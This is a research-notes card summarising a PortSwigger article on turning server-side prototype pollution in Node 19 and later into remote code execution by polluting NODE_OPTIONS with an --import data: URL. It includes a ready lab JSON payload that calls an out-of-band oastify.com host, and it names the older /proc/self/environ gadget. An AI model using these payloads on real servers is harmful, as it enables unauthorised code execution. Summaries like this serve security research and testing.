# Extract: Heyes - Exploiting prototype pollution in Node without the filesystem

- **Vuln type / sub-variant:** SSPP -> RCE gadget that needs NO writable file (modern Node `--import` data: URL).
- **Target type:** Node >= 19 app with an SSPP source and a `child_process.fork()` (or similar) sink.
- **Recon signal:** SSPP confirmed; a request asynchronously spawns a Node child process.
- **Root cause:** `fork()`/spawn options (`NODE_OPTIONS`, `execArgv`) are inherited from the polluted prototype; Node `--import` accepts a `data:text/javascript,...` module.
- **Exploitation steps:**
  1. Pollute `Object.prototype.NODE_OPTIONS = "--import=\"data:text/javascript,<JS>\""`.
  2. When a child process spawns, the data: URL module runs arbitrary JS (e.g. import `node:fs` to write a file, `node:dns` to ping Collaborator, or `child_process` for a shell).
  3. Lab payload: `"__proto__":{"NODE_OPTIONS":"--import=\"data:...dns.lookup('ID.oastify.com',x=>1)\""}`.
- **Bypasses used:** data: URL avoids needing a file on disk (unlike the classic `--require /proc/self/environ`); works where the filesystem is read-only / unknown.
- **Impact:** Full RCE from SSPP with zero filesystem writes.
- **Bounty:** n/a (research; Node devs declined - "not an entrypoint security issue").
- **Lesson / pattern:** On Node >= 19, `NODE_OPTIONS=--import=data:...` is the cleanest PP->RCE gadget: no upload, no writable path. Keep both the `--require /proc/self/environ|cmdline` (older) and `--import data:` (newer) gadgets in the toolkit.
- **Source:**
  - Title: Exploiting prototype pollution in Node without the filesystem
  - Author: Gareth Heyes (PortSwigger Research)
  - URL: https://portswigger.net/research/exploiting-prototype-pollution-in-node-without-the-filesystem
  - Date: 2023-03-23
  - Disclosed report: none
  - Raw file: `sources/prototype-pollution/07-portswigger-heyes-node-without-filesystem.md`
